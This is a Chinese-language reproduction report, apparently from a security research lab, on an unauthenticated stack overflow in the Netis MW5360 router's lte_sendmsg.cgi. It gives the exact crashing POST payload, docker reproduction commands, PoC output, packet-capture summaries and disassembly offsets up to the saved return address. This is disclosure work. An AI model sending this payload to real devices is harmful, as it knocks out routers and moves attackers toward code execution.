# VULN-mw5360-31-stkof-ltesendmsg-sscanf —— Netis MW5360 V1.0.1.7563 lte_sendmsg.cgi sscanf 30×%s 栈缓冲区溢出（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE），`IGD_CGI_FUN_MAP` 第 10 项 `lte_sendmsg.cgi` → handler `lte_sendmsg`（0x41e050，flags=0x2，免登录）
- 类型：CWE-121 栈缓冲区溢出 —— `sscanf(lte_phone, " %s %s ... %s ", ...)` 的 30 个 `%s` 无宽度限制，写进 30 个步长 0x400 的栈槽（首个在 `$fp+0xa8`，最后一个在 `$fp+0x74a8`）
- 触发：未认证 `POST /cgi-bin/lte_sendmsg.cgi`，`lte_phone` 为 29 个 `1` + 一个 3000 字节的 `A`（空格用 `%20` 编码），其余字段任意
- 可观察现象（对照 → 触发）：
  - 对照：`lte_phone=1 2 3 4 5`（短 token）→ HTTP 200 `["SUCCESS"]`，boa.log 无崩溃记录
  - 触发：第 30 个 token 3000 字节 → HTTP 200 且 **body 为空**（CGI 中途死掉），
    `/var/log/boa.log` 新增 `qemu: uncaught target signal 11 (Segmentation fault) - core dumped`；
    此后 `boa` 仍在服务（`GET /login.html` 200），再发一条正常 lte_sendmsg 又返回 `["SUCCESS"]`（无残留锁）
- 证据（本目录）：
  - `evidence/VULN-mw5360-31-stkof-ltesendmsg-sscanf.pcap` —— 82 帧真实抓包（sha256 见 `evidence/SHA256SUMS`）
  - `poc/vuln-mw5360-31-stkof-ltesendmsg-sscanf.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1（按实测：未认证即可触发、单次稳定 SIGSEGV 掉 CGI 子进程）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5（High）**
（说明：只计“稳定崩溃”的 A:H；同一溢出可覆盖保存的 `$ra`，未进一步验证代码执行，不声称 RCE，见 §7。）

## 2. 前置条件与边界

- 不需要任何会话 Cookie：PoC 全程未带 `Cookie`，请求前用 `skk_get.cgi` 的 `routerState` 确认
  `login_flag=0`（未登录态）。`lte_sendmsg.cgi` 在 `IGD_CGI_FUN_MAP` 里 flags=0x2（免登录位）。
- 不需要非默认配置：容器出厂 MIB 即可。
- 请求编码要点：该固件的表单解析把 `%20` 解成空格，但**不把 `+` 解成空格**（实测：用 `+`
  分隔时 7 个 token 不分开，反而走远路超时；用 `%20` 分隔时短 token 正常返回 `["SUCCESS"]`）。
  PoC 因此把 urlencode 结果里的 `+` 全替换为 `%20`。
- 每次请求有约 5 秒的固定等待：handler 开头调 `CheckCmdQueue()`（libapmib 0x1e304），该函数是
  “忙就 sleep(1) 再看”的循环，等上一批 AT 指令队列排空（对照请求从 TCP POST 到 200 用了
  5.10 s，触发请求 3.07 s，见 §5.1 时间戳）。这是正常流程，不是 PoC 的等待。
- 该溢出的边界行为（实测 + 静态互证）：
  - token 超过约 0x40c 字节即覆盖保存的 `$ra`（`$fp+0x74a8` → `$fp+0x78b4`，0x40c 字节差）；
  - token 1100 字节时溢出确实发生（已 dump 进程栈确认 A 串在 `fp+0x74a8`），但**不崩**：
    handler 随后进入循环第 30 次，把该 token 当手机号交给 `LteSendMsg`，其内部走到
    `lte_putAtCmdQueue`（libapmib）的等待循环，进程卡睡不再返回，因此本 PoC 用 3000 字节的 token；
  - token 3000 字节时，写越过 8 MB 客栈映射的栈顶 0x2b2ac000（实测该进程第 30 槽在 0x2b2ab5d0，
    距栈顶 0xa30=2608 字节），落进上面的 r--p 只读页 → `sscanf` 内部 SIGSEGV，请求在写回响应前终止。
- 与已交付条目的关系：不同的 endpoint/函数。现有 skk_set.cgi 栈溢出（VULN-06/07/09/22/23、
  CVE-2026-152159）、login.cgi 溢出（VULN-08）、argv[0] 溢出（VULN-21）都在别的 handler；
  VULN-04（atcommand）命令注入也是别的入口。本条是 `lte_sendmsg.cgi` 的 `lte_sendmsg`
  里 `sscanf` 的 30 路无界 `%s`。
- 未验证：真实设备、认证态、RCE（见 §7）。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （`docker images` 自发现：按 tag `:1.0.1.7563` 取仓库名；镜像命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563.bin`，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （解包出的厂商 rootfs 原样入镜像；`/bin/netis.cgi` 是保留 argv[0] 的 host wrapper，实际执行
  未改动的 vendor `/bin/netis.cgi.mips`，MIPS32-LE/uClibc，qemu-mipsel-static 11.1.2）
- 容器启动：`docker run -itdP --name mw5360_get2_12 netis-mw5360:1.0.1.7563`（镜像名按 `docker images` 自发现），
  `docker port mw5360_get2_12 80/tcp` 得宿主端口 56444
- 容器内观测（lab 特有）：需要 `docker exec mw5360_get2_12 /hostbin/busybox sh -c "cat /var/log/boa.log"`
  读取 boa 日志里的崩溃行（qemu 的 stderr 也写在 boa.log 里）；真实设备上对应的是内核/进程
  崩溃日志。PoC 通过 `docker ps` 按端口反查容器名，属于 lab 辅助步。

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# 0) 本机 macOS 的垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 起一个全新容器（基线要求：boa.log 里没有 "uncaught target signal 11"）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E ':1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_get2_12 "$IMG"
PORT=$(docker port mw5360_get2_12 80/tcp | sed 's/.*://')
# 等 /login.html 返回 200

# 2) 手动跑 PoC（可选先验证；跑完 boa.log 已有崩溃行，需新容器再跑）
python3 poc/vuln-mw5360-31-stkof-ltesendmsg-sscanf.py --target http://127.0.0.1:$PORT

# 3) 一体化抓包 + 严格验证（新容器）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-31-stkof-ltesendmsg-sscanf.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-31-stkof-ltesendmsg-sscanf \
    --iface lo0 --capture-port $PORT --max-secs 60

# 4) 写报告后，用同一 nonce 复跑（新容器）并回写 MANIFEST
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-31-stkof-ltesendmsg-sscanf.py \
    --target http://127.0.0.1:$PORT2 --cve VULN-mw5360-31-stkof-ltesendmsg-sscanf \
    --nonce RV-f6d79ff1e197d3880cf19b9d --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-31-stkof-ltesendmsg-sscanf.pcap`，82 帧，sha256
  `f5fbb622a482034351f5cf30243af0e5c1aab07ddb65e33d815d50c297679a85`
- 本次运行 nonce：`RV-f6d79ff1e197d3880cf19b9d`（`X-Repro-Nonce` 头，PCAP 原始字节里可检索到，
  repro-verify 已校验）
- 逐流摘要（`tshark -d tcp.port==56444,http -Y http`，帧号 / 相对时间 / 方向）：
  - frame 5 t=0.00: `GET /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState`
    → frame 25 t=0.22: 200（`login_flag`:`0`，未登录）
  - frame 34 t=0.25: `POST /cgi-bin/lte_sendmsg.cgi`（对照，Content-Length 66：
    `lte_msg_type=1&lte_phone=1%202%203%204%205&lte_msg=x&data=x&time=y`）
    → frame 39 t=5.34: 200，body `["SUCCESS"]`（hex 5b2253554343455353225d；中间 5.09 s 为
    `CheckCmdQueue` 等待）
  - frame 49 t=5.52: `POST /cgi-bin/lte_sendmsg.cgi`（触发，Content-Length 3165：
    `lte_phone=` + 29 个 `1` 用 `%20` 分隔 + 3000 个 `A`）→ frame 52 t=8.60: 200，body **为空**
  - frame 61 t=8.80: `GET /login.html` → frame 63: 200（5107 字节，boa 仍活着）
  - frame 75 t=8.83: `POST /cgi-bin/lte_sendmsg.cgi`（再发对照 66 字节）→ frame 79 t=13.91: 200 `["SUCCESS"]`
  - 均从 127.0.0.1 临时端口发往 127.0.0.1:56444

### 5.2 关键响应 / 日志

PoC 在本条抓包 run 上的输出（同 nonce）：

```
[PASS] baseline: boa.log has no 'uncaught target signal 11' line: signal_lines=0
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no cookie sent): HTTP 200 login_flag=0
[PASS] control: lte_phone='1 2 3 4 5' (short tokens) -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: short tokens add no signal line to boa.log: signal_lines 0->0
[PASS] trigger: lte_phone=29x'1'+3000x'A' does not return ["SUCCESS"] (CGI dies mid-request): HTTP 200 body=''
[PASS] trigger: boa.log records 'uncaught target signal 11 (Segmentation fault)': signal_lines 0->1 tail=boa: starting server pid=26, port 80 | qemu: uncaught target signal 11 (Segmentation fault) - core dumped
[PASS] boa still serving /login.html (only the CGI dies): HTTP 200
[PASS] after crash: normal lte_phone request returns ["SUCCESS"] again: HTTP 200 body='["SUCCESS"]'
REPRO_VERDICT: PASS …
```

崩溃后容器内确认：`/var/log/boa.log` 末尾为
`qemu: uncaught target signal 11 (Segmentation fault) - core dumped`；
`lte_sendmsg.cgi` 的 qemu 子进程消失、`boa` 仍在；`/tmp/lock_all.lock` 不存在（这条路径不设锁）。

补充实测（栈布局，非本次抓包 run）：
- 在另一个容器上发 `lte_phone = 29 个 1 + 1100 个 A`（%20 分隔），请求挂在 20 s 超时；
  用 `docker exec` 读 `/proc/PID/mem` 导出 8 MB 客栈并 dump：
  - 槽 0（`$fp+0xa8`）在 0x2b2a41d0，内容 `31 00 ...`（即 "1"）；→ `$fp` = 0x2b2a4128
  - 槽 29（`$fp+0x74a8`）在 0x2b2ab5d0，内容为 1100 个 `41`（A）后接 NUL；
  - 栈映射 0x2aaac000–0x2b2ac000（8 MB，rw-p），其上 0x2b2ac000–0x2b2ad000 是 r--p
    → 槽 29 到栈顶 0xa30=2608 字节。
  由此 3000 字节 token 必越过 0x2b2ac000 落进 r--p 页，与复现到的 SIGSEGV 一致。

### 5.3 静态依据（`/bin/netis.cgi.mips`，基址 0x400000，符号来自 .dynsym）

- `IGD_CGI_FUN_MAP`（0x43a8c0，12 字节表项）第 10 项：
  `{"lte_sendmsg.cgi" (0x425608), 0x41e050 (lte_sendmsg), flags=0x2}`
  → `IGD_GetCgiHandler`（0x407900）对 flags&2 直接放行（未登录也可达）。
- `lte_sendmsg`（0x41e050）栈帧 0x78b8：`sw $ra, 0x78b4($sp)`（0x41e054），`$fp` 即 `$sp`：
  - 0x41e094 / 0x41e0ac / 0x41e0c4 / 0x41e0dc / 0x41e0f4：5 个 `get_form_value`，分别取
    `lte_msg_type`（0x428f14 → 0x9c）、`lte_phone`（0x428f24 → 0x94）、`lte_msg`（0x428f30 → 0x98）、
    `data`（0x428f04 → 0xa0）、`time`（0x428f0c → 0xa4）
  - 0x41e168：`strlen(lte_phone)`，`sltiu 4` 要求长度 ≥ 4，否则走错误分支
  - 0x41e1b4：`memset($fp+0xa8, 0, 0x7800)` —— 30 个 0x400 槽（0xa8 + 30*0x400 = 0x78a8）
  - 0x41e1e8：`removecharactertospace(lte_phone, strlen(lte_phone), ';')`
  - 0x41e360：`sscanf(lte_phone, " %s %s ... %s ", slot0, slot1, ...)`，格式串在 0x428f38
    （30 个 `%s`，无字段宽度）；目标：a2=`$fp+0xa8`、a3=`$fp+0x4a8`，其余 28 个由
    0x10($sp)..0x7c($sp) 传入（`$fp+0x8a8` … `$fp+0x74a8`）
  - 0x41e3ec：循环上界 `slti 0x1e`（30）；0x41e3d0 对每个非空槽调
    `LteSendMsg(0x88, slot, lte_msg, strlen(lte_msg), data, time)`（0x41ce84），
    其开头 `strlen(phone)<7` 早退（0x41cf44），否则 `LteSendMsg` 走 Base64decode / 分段 /
    `LteSendMessage`（0x41cb94）→ `lte_putAtCmdQueue`（libapmib 0x1e7d8，含 sleep(1) 死等循环）
  - 0x41e3f8/0x41e404：循环结束看最后返回值（0x8c）：0 → `printf("[\"SUCCESS\"]")`（0x428c6c），
    非 0 → `printf("[\"%d\"]", 1)`（0x428b88）
- 距离：槽 29 起于 `$fp+0x74a8`，保存的 `$ra` 在 `$fp+0x78b4` → 0x40c 字节。
  `sscanf` 的 `%s` 不设宽度，token 长度 = 写入长度 + 1 字节 NUL → 无界写。
- handler 开头 0x41e110 附近调用 `SetATCmdRun_Status`、0x41e118 调用 `CheckCmdQueue`
  （libapmib 0x1e304：`while(忙) sleep(1)`），解释了每次请求的 5 s 等待。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 无请求 | boa.log 无 signal 11 行 | signal_lines=0 |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0` | `login_flag=0` |
| 对照 | `lte_phone=1 2 3 4 5`（%20） | 200 `["SUCCESS"]`、无崩溃 | 200 `["SUCCESS"]`、signal_lines 0→0 |
| 触发 | `lte_phone=29×1 + 3000×A`（%20） | CGI 崩掉：空 body | 200、空 body |
| 触发证据 | 读 `/var/log/boa.log` | 出现 signal 11 行 | `qemu: uncaught target signal 11 (Segmentation fault) - core dumped` |
| 服务存活 | `GET /login.html` | 200 | 200 |
| 恢复 | 再发对照请求 | 200 `["SUCCESS"]` | 200 `["SUCCESS"]` |

判定：同时满足「对照不崩 + 触发稳定 SIGSEGV（日志新增 signal 11 行、空 body）+ 服务可恢复」→ PASS
（`repro-verify.sh` 严格判读，PCAP 含本次 nonce）。

## 7. 没测 / 未成功的部分（如实边界）

- **RCE 未验证**：溢出在 `sscanf` 内写越栈顶只读页而 SIGSEGV，未构造可控跳转；即使不越页，
  保存的 `$ra` 被覆盖后 handler 还会先卡在 `LteSendMsg` 的队列等待里，本 PoC 未尝试让溢出后
  的流程返回。故 CVSS 只按 A:H 记 7.5。
- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证；真机上栈顶映射、
  页属性、看门狗重启未测。qemu 的 `uncaught target signal 11` 行在真机上对应的应是别的
  崩溃日志（如 kernel segfault 记录）。
- **未测认证态**：验证的是出厂默认 MIB、无 Cookie 的请求。
- **阈值只做了粗略验证**：1100 字节（越 `$ra` 但不越栈顶）不崩、3000 字节崩；根据栈 dump
  估算精确界在 2608 字节附近（槽 29 到栈顶 0xa30），未逐字节标定。
- **未测其它切分方式**：例如 token 放在前面的槽（第 1 个槽起写）等，本 PoC 只用“29 个短 token
  + 第 30 个长 token”的布局。
- **未测 `lte_msg`/`data`/`time` 字段的其它路径**：`LteSendMsg` 里还有
  `memcpy($fp+0x8c, lte_msg, strlen(lte_msg))` 等写缓冲的路径（0x41cf88），本轮只验证了
  `lte_phone` 的 sscanf 溢出。
- **未测 `type`/其它 `lte_msg_type` 分支**：`lte_msg_type` 只作为 atoi 传进 `LteSendMsg`，
  本轮固定为 1。

## 8. 参考

- 静态工具：`agents/main_lead/dis2.py`（带符号注释的 MIPS32-LE 反汇编）与 `netis.cgi.dis`
- 同固件其他交付：`REPORT-VULN-mw5360-04-cmdinj-atcommand.md`（另一个 LTE/AT 入口）、
  `REPORT-VULN-mw5360-06-stkof-portfwcheck-ipaddr.md`（skk_set.cgi 另一处栈溢出）、
  `REPORT-VULN-mw5360-09-stkof-wlbase-ssid.md`（Base64decode 栈溢出）
